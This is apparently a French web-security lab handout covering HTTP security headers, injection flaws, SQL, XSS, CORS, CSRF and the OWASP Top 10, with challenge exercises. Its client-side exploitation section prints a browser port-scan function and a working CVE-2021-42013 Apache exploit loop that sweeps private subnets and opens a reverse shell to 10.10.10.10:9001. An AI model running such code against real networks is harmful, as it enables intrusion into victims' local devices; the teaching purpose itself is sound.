**Attention :** HSTS est appliqué par le navigateur après réception de cet en-tête sur une connexion HTTPS sécurisée. Il ne protège pas, à lui seul, la toute première connexion HTTP, sauf si le domaine bénéficie notamment d'une politique de préchargement HSTS.

### Referrer-Policy

Objectif :

- Contrôler les informations transmises dans l'en-tête `Referer` lorsqu'un navigateur navigue vers une autre ressource.
- Réduire les fuites d'URL, de chemins ou de paramètres pouvant contenir des informations sensibles.

Exemple :

```
Referrer-Policy: strict-origin-when-cross-origin
```

Cette politique :

- Transmet généralement l'URL complète lors d'une navigation de même origine.
- Ne transmet que l'origine lors d'une navigation intersites sécurisée.
- Ne transmet pas le référent lors d'une navigation depuis HTTPS vers HTTP.

Une politique plus restrictive peut être utilisée :

```
Referrer-Policy: no-referrer
```

### Permissions-Policy

Objectif :

- Contrôler l'accès de certaines fonctionnalités du navigateur, comme la caméra, le microphone ou la géolocalisation.
- Réduire les possibilités d'utilisation abusive de ces fonctionnalités.

Exemple :

```
Permissions-Policy: camera=(), microphone=(), geolocation=()
```

Dans cet exemple, ces fonctionnalités sont désactivées pour le document concerné, sous réserve des règles d'application de la politique.

### Cache-Control

Objectif :

- Contrôler la mise en cache des réponses HTTP.
- Éviter que des données sensibles soient conservées ou réutilisées dans des conditions inappropriées.

Exemple :

```
Cache-Control: no-store
```

Cette directive demande aux caches de ne pas stocker la réponse.

Elle est particulièrement pertinente pour les pages contenant des données sensibles, telles que des informations bancaires, des données personnelles ou des informations de compte.

À distinguer de :

- `no-cache` : autorise le stockage, mais impose une validation avant réutilisation dans les conditions prévues par HTTP.
- `private` : interdit le stockage par les caches partagés, mais autorise le stockage dans un cache privé, comme celui du navigateur.

### Access-Control-Allow-Origin (CORS)

Objectif :

- Définir les origines autorisées à lire les réponses d'une ressource via les mécanismes CORS des navigateurs.
- Contrôler les échanges entre applications web hébergées sur des origines différentes.

Exemple :

```
Access-Control-Allow-Origin: https://app.example.com
```

Cette réponse autorise l'origine `https://app.example.com` à accéder à la réponse dans le cadre des règles CORS.

**Attention :** CORS n'est pas un mécanisme d'authentification ni une protection générale contre les requêtes malveillantes. Une configuration trop permissive, notamment avec des identifiants, peut exposer des données sensibles.

### Autres headers à connaître

#### Content-Type

Indique le type de contenu renvoyé :

```
Content-Type: application/json; charset=UTF-8
```

Le serveur doit choisir un type MIME cohérent avec le contenu réel de la réponse.

#### Content-Disposition

Contrôle notamment la manière dont un contenu est présenté ou téléchargé :

```
Content-Disposition: attachment; filename="document.pdf"
```

Cet en-tête peut être utile pour forcer le téléchargement d'un fichier plutôt que son affichage direct.

Le nom de fichier doit être traité avec précaution lorsqu'il dépend d'une entrée utilisateur.

#### X-Frame-Options

Permet de limiter l'intégration d'une page dans un cadre HTML (_iframe_), notamment pour réduire les risques de _Clickjacking_.

Exemple :

```
X-Frame-Options: DENY
```

Cette directive interdit l'affichage de la page dans un cadre, sous réserve de la prise en charge du navigateur.

Pour les applications modernes, la directive CSP `frame-ancestors` constitue une alternative plus flexible.

#### Server

Peut révéler le logiciel utilisé par le serveur :

```
Server: nginx
```

**Point de sécurité :** limiter les informations techniques exposées peut réduire les renseignements disponibles pour un attaquant. Cela ne remplace toutefois pas la mise à jour des logiciels ni leur configuration sécurisée.

---

## 5.6 Exemple d'une réponse HTTP sécurisée

Voici un exemple de réponse pour une page HTML nécessitant une configuration de sécurité renforcée :

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
X-Content-Type-Options: nosniff
Content-Security-Policy: default-src 'self'; script-src 'self'
Strict-Transport-Security: max-age=31536000
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()
Cache-Control: no-store
X-Frame-Options: DENY
Set-Cookie: session=abc123; Path=/; HttpOnly; Secure; SameSite=Strict

<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <title>Page sécurisée</title>
</head>
<body>
    <h1>Bienvenue</h1>
</body>
</html>
```

Cette configuration illustre plusieurs mécanismes de défense complémentaires :

- **Protection contre certaines attaques XSS :** CSP et `X-Content-Type-Options`.
- **Protection de la session :** attributs du cookie.
- **Protection des communications :** HSTS, en complément de HTTPS.
- **Réduction des fuites d'informations :** `Referrer-Policy`.
- **Restriction des fonctionnalités du navigateur :** `Permissions-Policy`.
- **Protection des données sensibles en cache :** `Cache-Control`.
- **Réduction du risque de Clickjacking :** `X-Frame-Options`.

Il ne s'agit pas d'une configuration universelle à copier sans adaptation. Par exemple, une application utilisant des scripts externes, des iframes ou des fonctionnalités de caméra devra ajuster ses politiques. HSTS doit être envoyé uniquement dans un contexte HTTPS approprié.

---

## 5.7 Points de vigilance en sécurité

Lors de l'analyse d'une réponse HTTP, il faut notamment vérifier :

- **Les codes de statut :** ne pas confondre authentification (`401`) et autorisation (`403`).
- **Les informations divulguées :** éviter les traces d'erreurs détaillées, les chemins internes et les informations techniques inutiles.
- **Les cookies :** utiliser les attributs adaptés au contexte de l'application.
- **Les en-têtes de sécurité :** vérifier leur présence, leur cohérence et leur compatibilité avec le fonctionnement du site.
- **Les redirections :** vérifier qu'une URL fournie par un utilisateur ne permet pas de rediriger arbitrairement vers un site externe.
- **La mise en cache :** éviter que les réponses sensibles soient stockées dans des caches inappropriés.
- **Les politiques CORS :** limiter les origines autorisées aux besoins réels de l'application.
- **Le contenu réellement retourné :** vérifier que le type MIME annoncé correspond au contenu transmis.

---

# 6. Principes fondamentaux de sécurité Web

Les applications web utilisent des contextes complexes: client, serveur web, application, base de données, API externes, ...

Afin de produire un contenu dynamique (par exemple une même interface permettant de vendre plusieurs produits, d'afficher différents profils utilisateurs ou encore les messages privés de chaque compte), l'application doit **générer du code HTML**.
De même, pour requêter une base de données il faut utiliser un langage (SQL pour les bases de données relationnelles) et que les requêtes doivent différer entre les différents utilisateurs pour n'obtenir que les informations auxquelles l'utilisateur a le droit d'accéder. L'application doit donc **générer la requête à partir des informations fournies par l'utilisateur**.

Si un programme, génère du code qui sera exécuté par la suite à partir de données utilisateur alors il peut être vulnérable aux injections s'il est mal sécurisé. Un utilisateur malveillant pourrait fournir des données spécialement construites afin qu'elles soient interprétées comme des instructions et modifient le comportement attendu du programme.

## 6.1 Ne jamais faire confiance aux données utilisateur

Toutes les données externes doivent être considérées comme non fiables:

* URL: chemin (*path*), paramètres (*query*)
* Corps/contenu de la requête
* Méthode et en-têtes HTTP (*Host*, *Referrer*, *Cookie*, ...)
* Données provenant d'API externes

---

## 6.2 Validation des entrées

Objectif: Vérifier qu'une donnée correspond au format attendu.

Exemples:

* Une date doit être une date valide.
* Un identifiant doit respecter un format précis.
* Un nombre doit être compris dans un intervalle.

---

## 6.3 Encodage des sorties

Principe:

> Valider les entrées, encoder les sorties.

Permet de limiter:

* Cross-Site Scripting (XSS)
* Injection HTML

Exemple:

Donnée:

```
<script>alert(1)</script>
```

Affichage sécurisé:

```
&lt;script&gt;alert(1)&lt;/script&gt;
```

| Le programme construit... | Interprété par...      | Vulnérabilité possible |
| ------------------------- | ---------------------- | ---------------------- |
| HTML                      | Navigateur             | XSS                    |
| SQL                       | Base de données        | SQL Injection          |
| Commande système          | Système d'exploitation | Command Injection      |
| Requête LDAP              | Serveur LDAP           | LDAP Injection         |
| Expression de template    | Moteur de templates    | SSTI                   |
| Requête XPath             | Moteur XPath           | XPath Injection        |

---

## 6.4 Authentification

Bonnes pratiques:

* Ne jamais stocker les mots de passe en clair.

* Utiliser un algorithme de hash adapté:

  * Argon2
  * bcrypt
  * scrypt
  * PBKDF2-HMAC-SHA-256 ou SHA-512

* Utiliser:

  * Utiliser une authentification multifacteur (MFA) robuste lorsque cela est possible
  * Limitation des tentatives
  * Gestion correcte des sessions

---

## 6.5 Gestion des sessions

Recommandations:

* Utiliser des identifiants de session aléatoires.
* Expirer les sessions.
* Régénérer l'identifiant après authentification.
* Protéger les cookies avec:

  * HttpOnly
  * Secure
  * SameSite

---

## 6.6 Protection CSRF

Principe: Une requête malveillante peut être envoyée depuis un autre site.

Protection:

* Token CSRF unique par session.
* Vérification du header Origin.
* Cookie SameSite.

---

## Exercice 8

Trouvez le mot de passe de l'utilisateur `admin` du `/challenge5`.

## Exercice 9

1. Authentifiez-vous sur le `/challenge6` avec `admin` et `pass`.
2. Injectez une balise `script` dans la page HTML `home`.

> Comment le serveur peut-il bien connaître votre nom d'utilisateur alors que vous n'envoyez plus les données d'authentification ?

---

# 7. Comprendre les vulnérabilités d'injection les plus courantes

Tous les flux de données peuvent être concernés par des vulnérabilités par injection dès lors qu'ils sont interprétés selon une syntaxe définie. Pour extraire les informations d'un flux textuel, un _parser_ (analyseur syntaxique) reconnaît des tokens à partir de caractères spécifiques, notamment les délimiteurs, dont l'interprétation est définie par une grammaire. Si un utilisateur peut injecter ces caractères sans filtrage adapté, il peut introduire de nouveaux tokens dans le flux, qui seront interprétés si la syntaxe et la grammaire le permettent. Ainsi, lorsqu'un programme génère un flux destiné à être interprété à partir de données contrôlées par un utilisateur, un filtrage absent ou insuffisant des entrées ou des sorties peut permettre à un attaquant de modifier la structure ou la sémantique du flux et, potentiellement, de détourner son interprétation. C'est le principe général des vulnérabilités par injection, comme les injections SQL, HTML ou de commandes système.

Lorsqu'un backend génère une requête SQL à partir de données utilisateur insuffisamment filtrées, la syntaxe SQL peut être injectée afin de modifier la requête exécutée. Le même principe s'applique lorsque le backend génère du HTML ou du JavaScript, des templates interprétés par un moteur de rendu ou des lignes de commande exécutées par le système : des données contrôlées par l'utilisateur peuvent être interprétées comme des instructions plutôt que comme de simples données. Cependant, les syntaxes injectables ne se limitent pas à celles utilisées pour générer du code. Les protocoles de communication, comme HTTP, définissent également une syntaxe dont l'interprétation peut être détournée. Les formats de stockage et d'échange de données, comme JSON, CSV ou XML, ce dernier partageant des origines historiques et certaines conventions syntaxiques avec HTML, peuvent eux aussi être concernés. Enfin, les URL possèdent leur propre syntaxe et peuvent être manipulées pour modifier leur interprétation ou provoquer des comportements inattendus.

La sécurité du backend est donc essentielle, mais elle ne suffit pas à couvrir toutes les possibilités d'injection. Le frontend peut lui aussi construire ou modifier des contenus interprétés par le navigateur. JavaScript permet notamment de rendre les pages dynamiques, d'ajouter du HTML dans le document ou d'évaluer du code JavaScript. Si des données non fiables sont intégrées à ces contenus sans traitement adapté au contexte, elles peuvent être interprétées comme du HTML ou du code exécutable, entraînant notamment des vulnérabilités de type _Cross-Site Scripting_ (XSS). La prévention des injections nécessite ainsi de prendre en compte chaque syntaxe interprétée, chaque frontière entre données et instructions, ainsi que le contexte dans lequel les données sont utilisées.

Prenons une application backend qui enregistre les utilisateurs et leurs permissions dans un fichier CSV. Le fichier utilise deux colonnes séparées par une virgule : `user,permission`.

Le fichier contient initialement l'en-tête suivant:

```
user,permission
```

Lorsqu'un utilisateur est créé, l'application récupère son nom et lui attribue la permission `user`. Elle construit ensuite une ligne CSV en concaténant le nom fourni et la permission attribuée:

```python
username = input("Nom d'utilisateur : ")
permission = "user"

with open("users.csv", "a") as file:
    file.write(username + "," + permission + "\n")
```

Pour un nom d'utilisateur classique, comme `alice`, le code ajoute la ligne suivante:

```
alice,user
```

Le résultat respecte bien le format attendu: chaque ligne contient deux colonnes, le nom de l'utilisateur et sa permission.

Imaginons maintenant qu'un utilisateur fournisse le nom suivant:

```
test,admin
test1
```

Cette entrée contient deux caractères importants pour la syntaxe CSV:

- `,` est le séparateur de colonnes ;
- `\n` représente ici un saut de ligne, qui sépare deux enregistrements.

Le backend ne vérifie pas ces caractères et concatène directement l'entrée avec la permission attribuée. Le contenu ajouté au fichier devient alors:

```
test,admin
test1,user
```

L'application pensait ajouter un seul utilisateur avec la permission `user`. Pourtant, elle a ajouté deux lignes et modifié la structure du fichier.

Lorsque le parser lit le fichier, il interprète les virgules comme des séparateurs de colonnes et les sauts de ligne comme des séparateurs d'enregistrements.

Il obtient donc les données suivantes:

| `user` | `permission` |
| --- | --- |
| `test` | `admin` |
| `test1` | `user` |

Le parser ne peut pas savoir que la première ligne provient d'une entrée utilisateur malveillante. Du point de vue de la syntaxe CSV, le contenu est valide: il contient bien deux colonnes séparées par une virgule.

L'utilisateur `test` se retrouve donc associé à la permission `admin`, alors que l'application n'avait jamais prévu de lui attribuer cette permission. La permission `user` réellement attribuée par l'application est associée à un autre utilisateur, `test1`.

Le problème ne vient pas nécessairement du parser CSV. Celui-ci remplit son rôle: il interprète le flux selon les règles du format.

Le problème vient du backend, qui n'a pas vérifié les données fournies par l'utilisateur. En insérant directement l'entrée utilisateur dans le flux, il a permis à cette entrée de modifier la structure des données. Le backend aurait dû refuser l'ajout de caractères spéciaux comme les virgules et les sauts de ligne ou aurait dû les *échapper* si la syntaxe l'avait permis.

Une fois le fichier généré, le parser ne dispose d'aucune information lui permettant de distinguer les séparateurs ajoutés par l'application de ceux fournis par l'utilisateur.

## 7.1 Base de données relationnelle

> Une base de données relationnelle organise les informations dans des *tables* composées de *lignes (enregistrements)* et de *colonnes (attributs)*. Les données sont manipulées grâce au langage **SQL (Structured Query Language)**.

Une table de base de données peut être représentée ainsi:

```
utilisateurs
+----+----------+----------------+
| id | username | password       |
+----+----------+----------------+
| 1  | admin    | ********       |
| 2  | alice    | ********       |
| 3  | bob      | ********       |
+----+----------+----------------+
```

| Notion        | Description                                                                                                                     |
| ------------- | ------------------------------------------------------------------------------------------------------------------------------- |
| Table         | Ensemble d'enregistrements décrivant un même type d'objet (proche d'une classe en POO).                                         |
| Ligne         | Un enregistrement représentant une instance (proche d'un objet en POO).                                                         |
| Colonne       | Une propriété commune à tous les enregistrements (proche d'un attribut).                                                        |
| Clé primaire  | Colonne (ou ensemble de colonnes) identifiant de manière unique un enregistrement.                                              |
| Clé étrangère | Colonne faisant référence à la clé primaire d'une autre table afin de représenter une relation entre deux ensembles de données. |

Exemple:

```sql
SELECT * FROM utilisateurs;
```

```sql
INSERT INTO utilisateurs(username) VALUES ('alice');
```

```sql
UPDATE utilisateurs SET username='bob' WHERE id=1;
```

```sql
DELETE FROM utilisateurs WHERE id=3;
```

Lorsqu'un utilisateur saisit son identifiant et son mot de passe, l'**application construit une requête SQL** afin de rechercher l'utilisateur correspondant dans la base de données.

```sql
SELECT id FROM utilisateurs WHERE username = '{username}' AND password = '{hashed_password}';
```

Historiquement, la première défense consistait à **échapper** (*escaping*) les caractères spéciaux afin qu'ils ne soient plus interprétés comme des éléments du langage SQL.

Par exemple, avec une telle fonction, le username:

 - `admin'1` devient `admin\'1`
 - `admin\1` devient `admin\\1`.

Cette approche s'est révélée difficile à appliquer correctement: il suffisait qu'un développeur oublie d'échapper une valeur ou construise une partie de la requête différemment pour réintroduire une vulnérabilité.

Afin d'éviter les vulnérabilités d'injection, il est recommandé de ne plus **insérer directement** les valeurs dans les requêtes, mais d'utiliser des **requêtes préparées**.

Les **requêtes préparées** séparent les instructions SQL des données. La requête est d'abord analysée par le moteur de base de données, puis les paramètres sont transmis séparément. Leur contenu est alors toujours interprété comme des données, quel que soit leur format.

Par exemple:

```sql
SELECT id FROM utilisateurs WHERE username = ? AND password = ?;
```

```
Paramètre 1: admin
Paramètre 2: pass
```

C'est le moteur de base de données qui associe les paramètres à la requête en garantissant qu'ils seront toujours interprétés comme des données.

### À retenir :

> Une requête SQL est une instruction destinée à être interprétée par le moteur de base de données. Si une application construit cette instruction en y insérant directement des données contrôlées par un utilisateur, elle peut devenir vulnérable à une **injection SQL**. Les requêtes préparées permettent de **distinguer les instructions des données**, empêchant ainsi qu'une donnée soit interprétée comme du code SQL.

Points de sécurité:

* Utiliser des requêtes préparées.
* Ne jamais concaténer une entrée utilisateur dans une requête SQL.
* Appliquer le principe du moindre privilège aux comptes SQL.

---

## 7.2 JavaScript

> JavaScript est le langage exécuté par le navigateur. Il permet de modifier le contenu de la page, de réagir aux actions de l'utilisateur et de communiquer avec le serveur sans recharger la page.

Le **DOM (Document Object Model)** est une représentation de la page Web sous forme d'arbre. Chaque élément HTML devient un objet que JavaScript peut lire ou modifier.

```
document
│
├── html
│   ├── head
│   └── body
│       ├── h1
│       ├── p
│       └── div
```

Lorsqu'une application construit une page HTML à partir de données fournies par un utilisateur, elle doit **distinguer le contenu du code HTML**. Si des données utilisateur sont interprétées comme du HTML ou du JavaScript, un attaquant peut modifier le comportement de la page.

### Exemples:

Obtenir un élément:

```javascript
const titre = document.getElementById("titre");
```

Modifier son texte:

```javascript
titre.textContent = "Bonjour";
```

Modifier le contenu HTML:

```javascript
titre.innerHTML = "<b>Bonjour</b>";
```

Les méthodes qui interprètent une chaîne de caractères comme du HTML peuvent introduire une vulnérabilité **Cross-Site Scripting (XSS)** lorsqu'elles reçoivent des données contrôlées par un utilisateur. Dans ce cas, le navigateur ne distingue plus les données du code HTML ou JavaScript et peut exécuter des instructions injectées par un attaquant.

```javascript
const url = new URL(window.location.href);
titre.innerHTML = "<h1>" + url.search + "</h1>";
```

Il est recommandé de construire les éléments HTML avec les APIs javascript et d'ajouter du contenu texte ensuite, exemple:

```javascript
const url = new URL(window.location.href);
const titre = document.createElement("h1");
titre.textContent = url.search;
document.body.appendChild(titre);
```

| Méthode           | Interprète du HTML     |     Risque XSS |
| ----------------- | ---------------------- | -------------: |
| `textContent`     | Non                    |         Faible |
| `innerText`       | Non                    |         Faible |
| `setAttribute()`* | Non (selon l'attribut) | Faible à moyen |
| `innerHTML`       | Oui                    |          Élevé |

> `eval()` interprète une chaîne de caractères comme du code JavaScript. Son utilisation est **fortement déconseillée** car elle peut conduire à l'exécution de code fourni par un utilisateur.

### À retenir:

> Une page HTML est interprétée par le navigateur. Si une application construit cette page en y insérant directement des données contrôlées par un utilisateur, celles-ci peuvent être interprétées comme du code HTML ou JavaScript. Les méthodes telles que `textContent` permettent de **distinguer les données du code HTML**, limitant ainsi les risques de **Cross-Site Scripting (XSS)**.

Points de sécurité:

* Attention aux manipulations du DOM.
* Éviter l'utilisation dangereuse de:

  * innerHTML
  * eval()

* Préférer :

  * textContent
  * méthodes d'encodage

> Quelles sont les différences majeures entre une XSS et une injection SQL ? Ce sont toutes les deux des vulnérabilités d'injection mais elles diffèrent dans le langage injecté (la syntaxe), le composant, car la XSS est une injection de code interprétée côté client mais l'injection SQL est interprété sur la base de données (souvent considéré côté serveur, bien que le serveur Web et la base de données sont souvent deux serveurs différents, avec des accès différents) et par conséquent les impacts sont différents.

## 7.2.1 Exploitation côté client

L'utilisation de JavaScript malveillant peut être due à une vulnérabilité dans l'application Web mais elle peut aussi être l'œuvre d'un site malveillant. Lorsqu'un utilisateur visite un site Web, il accepte de traiter des ressources et des contenus contrôlés par le serveur. Ce dernier peut alors exploiter différentes ressources du client:

- **Les informations et les stockages**: cookies, stockage local (`localStorage`, `sessionStorage`, IndexedDB), le contenu et les API de la page ou du site exploité en cas de XSS, cache, fichiers accessibles via les API du navigateur, etc. Ces ressources sont soumises à des restrictions d'accès et d'isolation, mais une vulnérabilité du navigateur ou une mauvaise configuration peut permettre de contourner certaines protections.

La sandbox du navigateur protège le système de fichiers contre la lecture arbitraire de fichiers. Cependant, un serveur peut envoyer des fichiers malveillants au client sous forme de téléchargements. Ces fichiers devront être exécutés par l'utilisateur pour compromettre le système (rappel: Windows permet leur exécution au clic depuis l'interface graphique; SmartScreen constitue un renforcement de la sécurité du système, mais n'est pas infaillible).

Dans certains cas, aucune interaction supplémentaire de l'utilisateur n'est nécessaire. Par exemple, la CVE-2017-0290 affecte Microsoft Defender et illustre le risque lié au traitement automatique de fichiers spécialement conçus. Une vulnérabilité dans un composant chargé d'analyser les fichiers peut ainsi être exploitée sans que l'utilisateur ait besoin d'ouvrir explicitement le fichier.

- **Le réseau**: le navigateur peut effectuer des requêtes vers des services accessibles depuis la machine du client, notamment sur son réseau local. Un serveur malveillant peut chercher à identifier les équipements et les services accessibles, effectuer de la reconnaissance réseau et tenter d'atteindre des services vulnérables. Il peut notamment chercher à exploiter des interfaces d'administration, des services réseau mal configurés ou des logiciels vulnérables. Par exemple, un service vulnérable à une injection de commande sur un réseau local pourrait être exploité depuis le navigateur d'une victime connectée au même réseau afin de lancer un reverse shell vers le serveur de l'attaquant sur Internet.

> Un exemple de fonction pour faire de la reconnaissance avec un scan de port sur le réseau:

```js
async function probePort(host, port, timeoutMs = 800) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  const start = performance.now();

  try {
    await fetch(`http://${host}:${port}`, {
      mode: "no-cors",
      signal: controller.signal,
    });
    clearTimeout(timer);
    return { port, elapsedMs: Math.round(performance.now() - start), outcome: "responded" };
  } catch (err) {
    clearTimeout(timer);
    return { port, elapsedMs: Math.round(performance.now() - start), outcome: err.name };
  }
}
```

> Un exemple d'exploitation de vulnérabilité sur le réseau (CVE-2021-42013, RCE dans Apache HTTPD):

```js
for (let i = 0; i <= 255; i++) {
  for (const port of [80, 8000, 8080, 8888, 443, 4443]) {
    for (const ip_base of ["192.168.0.", "192.168.1.", "172.16.0.", "172.17.0.", "172.18.0.", "10.0.0."]) {
      let host = ip_base + i.toString();
      try {
        await fetch(`http://${host}:${port}/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh%20-i%20%3E%26%20/dev/tcp/10.10.10.10/9001%200%3E%261`);
      } catch (err) {}
      try {
        await fetch(`https://${host}:${port}/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh%20-i%20%3E%26%20/dev/tcp/10.10.10.10/9001%200%3E%261`);
      } catch (err) {}
    }
  }
}
```

- **La puissance de calcul**: le processeur et le processeur graphique peuvent être sollicités par des traitements JavaScript, WebAssembly ou WebGL. Par exemple, un serveur malveillant peut exploiter le CPU ou le GPU pour effectuer du cryptomining.

- **Les périphériques et fonctionnalités du système**: caméra, microphone, géolocalisation, notifications et autres fonctionnalités exposées par les API du navigateur. Leur accès est généralement soumis à des permissions, mais des abus peuvent être exploités pour espionner l'utilisateur.

Le serveur légitime doit donc considérer les ressources de ses clients comme exposées à un environnement hostile. Les headers des réponses HTTP peuvent réduire certains risques encourus par les clients en cas d'exploitation du serveur. Ils peuvent notamment limiter les XSS, les requêtes intersites et l'utilisation des périphériques.

Le client doit considérer les contenus et les traitements proposés par un serveur comme potentiellement malveillants. La sécurité dépend notamment des protections du navigateur, du système d'exploitation, de leur configuration et de leur maintien à jour.

La visite d'une simple page Web constitue déjà une interaction avec du code et des données provenant d'un tiers.

Il faut également garder à l'esprit que les protections du navigateur peuvent devenir inefficaces si une vulnérabilité de celui-ci est exploitée. Bien qu'ils soient particulièrement protégés, les navigateurs présentent une très grande surface d'attaque. En effet, ils prennent en charge de nombreux formats et traitements : images, vidéos, compression des données, interprétation du HTML, du CSS et du JavaScript, mais aussi de WebAssembly. Ils prennent également en charge des protocoles comme HTTP, WebSocket ou WebRTC, ainsi que des technologies intégrées telles que WebGL et les graphismes 3D.

## 7.2.2 CORS (Cross-Origin Resource Sharing)

Bien que les navigateurs puissent effectuer des opérations de reconnaissances à la demande d'un site malveillant ou légitime mais compromis il reste limité dans ces actions.

Par exemple, si le site malveillant demande au navigateur d'effectuer une opération sur un routeur (*box d'accès Internet*) du réseau personnel, il peut estimer si le port 80 ou 443 est ouvert grâce au temps de réponse et au type d'erreur. En revanche, il ne peut pas lire le contenu, sauf si le site Web de destination l'autorise explicitement au travers d'un *headers* de réponse spécialement conçu. Cela empêche l'attaquant de lire les informations confidentielles dans la réponse, de déterminer la version du logiciel à l'aide du contenu et de savoir si la page demande des informations d'identification ou non dans son contenu.

Ce mécanisme de protection est appelé `Same-Origin Policy`, il est actif par défaut. Pour autoriser explicitement un site à lire la réponse de votre serveur, il faut l'ajouter dans le *header* `Access-Control-Allow-Origin` qui définit les sources autorisées grâce à CORS.

Protection:

- Limiter les *headers* `Access-Control-Allow-Origin`, `Access-Control-Allow-Methods`, `Access-Control-Allow-Credentials` et les restreindre au maximum, typiquement éviter la valeur: `*` particulièrement dangeureuse.
- Ne pas activer `Access-Control-Allow-Credentials: true` sans justification.

## 7.2.3 CSRF

Un navigateur peut effectuer des requêtes HTTP vers d'autres sites à la demande d'un contenu Web. Ces requêtes peuvent être réalisées dans le contexte de sécurité du navigateur et, sous certaines conditions, être accompagnées des informations d'authentification de l'utilisateur (notamment les cookies de session).

Un attaquant peut ainsi tenter de faire effectuer à un navigateur authentifié une opération sur un site tiers, sans que son utilisateur en ait conscience. Par exemple, si une victime est authentifiée sur son application bancaire et visite un site malveillant, ce dernier peut tenter de lui faire envoyer une requête de virement vers son application bancaire. Si l'application ne dispose pas de protections appropriées et que le navigateur transmet les informations d'authentification nécessaires, l'opération pourrait être effectuée avec les privilèges de la victime.

Ces requêtes, lorsqu'elles sont effectuées vers d'autres sites, sont appelées Cross-Site Request Forgery ou CSRF. Il est important de rappeler qu'en cas de XSS, il est également possible d'effectuer des CSRF ou des requêtes sur le même site. Dans ce second cas, les protections contre les CSRF ne fonctionneront pas, car l'origine est la même. Un attaquant pourrait, par exemple, créer un utilisateur administrateur à son nom à l'aide d'une XSS exécutée dans le contexte d'une session administrateur.

Le navigateur applique différentes politiques de sécurité pour encadrer les échanges intersites. Selon ces politiques, les requêtes vers des sites d'origines différentes seront autorisées ou bloquées.

Protections :

- Utilisation d'un **token CSRF aléatoire**, associé à la session et vérifié côté serveur.
- Vérification des en-têtes `Origin` et éventuellement `Referer`.
- Utilisation de l'attribut `SameSite` sur les cookies.
- Utilisation d'en-têtes comme `Sec-Fetch-Site`, qui permettent au serveur de déterminer le contexte de provenance d'une requête et d'appliquer des règles adaptées.
- Vérification de l'intention de l'utilisateur pour les opérations sensibles.
- Ne jamais effectuer d'opération modifiant un état avec une simple requête GET.

---

## Exercice 10

Dans le `/challenge7`, trouvez le mot de passe de l'utilisateur caché.

## 7.3 Bonnes pratiques

**TODO** -> SAST / DAST

---

# 8. OWASP Top 10

L'**OWASP** (*Open Worldwide Application Security Project*) est une organisation à but non lucratif dont l'objectif est d'améliorer la sécurité des applications. Elle publie gratuitement des guides, des méthodologies, des outils et des recommandations destinés aux développeurs, aux administrateurs système et aux auditeurs de sécurité.

L'une de ses publications les plus connues est l'**OWASP Top 10**, un classement des principales catégories de vulnérabilités rencontrées dans les applications Web. Ce document est régulièrement mis à jour afin de refléter l'évolution des technologies et des menaces. Il constitue aujourd'hui une référence largement utilisée dans les domaines du développement sécurisé, de l'audit et des tests d'intrusion.

Ce TP s'appuie sur l'**OWASP Top 10:2025** afin de structurer les différents types de vulnérabilités étudiés. Une catégorie présente dans la version **2021** (*A10 – Server-Side Request Forgery*) est également abordée, car elle reste fréquemment rencontrée dans les applications existantes, les outils d'audit et les supports de formation.

## A01 - Broken Access Control

Objectif: Vérifier que les utilisateurs ne peuvent accéder qu'aux ressources autorisées.

Points de contrôle:

* Vérification serveur des permissions.
* Séparation des rôles.
* Protection des API.

---

## A02 - Security Misconfiguration

Points de contrôle:

* Services inutiles désactivés.
* Messages d'erreur non verbeux.
* Headers de sécurité présents.
* Configuration HTTPS correcte.

---

## A03 - Software Supply Chain Failures

Points de contrôle:

* Dépendances utilisées.
* Versions vulnérables.
* Utilisation de sources de confiance pour les bibliothèques et dépendances.

---

## A04 - Cryptographic Failures

Points de contrôle:

* Utilisation correcte de HTTPS.
* Protection des données sensibles.
* Hashage correct des mots de passe.

---

## A05 - Injection

Inclut :

* XSS
* SQL Injection
* NoSQL Injection
* Command Injection
* LDAP Injection
* Template Injection (SSTI)

Protections :

* Requêtes paramétrées.
* Validation des entrées.
* Séparation données / commandes.

---

## A06 - Insecure Design

Points de contrôle:

* Présence d'une analyse de risques.
* Gestion correcte des scénarios abusifs.
* Principe du moindre privilège.

---

## A07 - Authentication Failures

Points de contrôle:

* Politique de mot de passe.
* Gestion des sessions.
* Protection contre le brute-force.

---

## A08 - Software or Data Integrity Failures

Points de contrôle:

* Vérification des mises à jour.
* Validation des fichiers importés.
* Sécurité du pipeline de développement.

---

## A09 - Security Logging and Alerting Failures

Points de contrôle:

* Présence de logs.
* Détection des événements suspects.
* Conservation adaptée des traces.

---

## A10 - Mishandling of Exceptional Conditions

Points de contrôle:

* Gestion correcte des erreurs.
* Pas de fuite d'informations.
* Gestion des cas inattendus.

---

## 2021:A10 - Server Side Request Forgery (SSRF)

Points de contrôle:

* Validation stricte des URL fournies par les utilisateurs.
* Mise en place d'une liste blanche des destinations autorisées.
* Interdiction d'accéder aux adresses internes (localhost, réseau privé, métadonnées cloud, etc.).
* Limitation des protocoles autorisés (HTTP/HTTPS uniquement si nécessaire).
* Journalisation et surveillance des requêtes sortantes.

---

# 9. Pour aller un peu plus loin...

## 9.1 Encore une vulnérabilité

Vous avez résolu les challenges `/challenge1`, `/challenge2`, ..., `/challenge7`, mais êtes-vous certains qu'il n'en existe pas d'autres ?

Certaines applications Web utilisent directement des informations fournies par le client comme référence pour identifier la ressource à afficher. Si le serveur ne vérifie pas correctement les autorisations, un utilisateur peut accéder à des ressources qui ne lui sont pas destinées.

## 9.2 Une démonstration d'une vulnérabilité évoquée: CSRF

1. Rendez-vous sur: http://localhost:8080/demo1.
2. Choisissez un nom d'utilisateur unique afin de vous identifier.
3. Envoyez un message.
4. Cliquez sur le lien fourni par l'attaquant et observez attentivement l'adresse affichée: http://XXXXX.XXX/XXXX
5. Après quelques secondes, l'attaquant aura envoyé un message en votre nom.

## 9.3 Une petite erreur de code, exploitable avec l'architecture de production

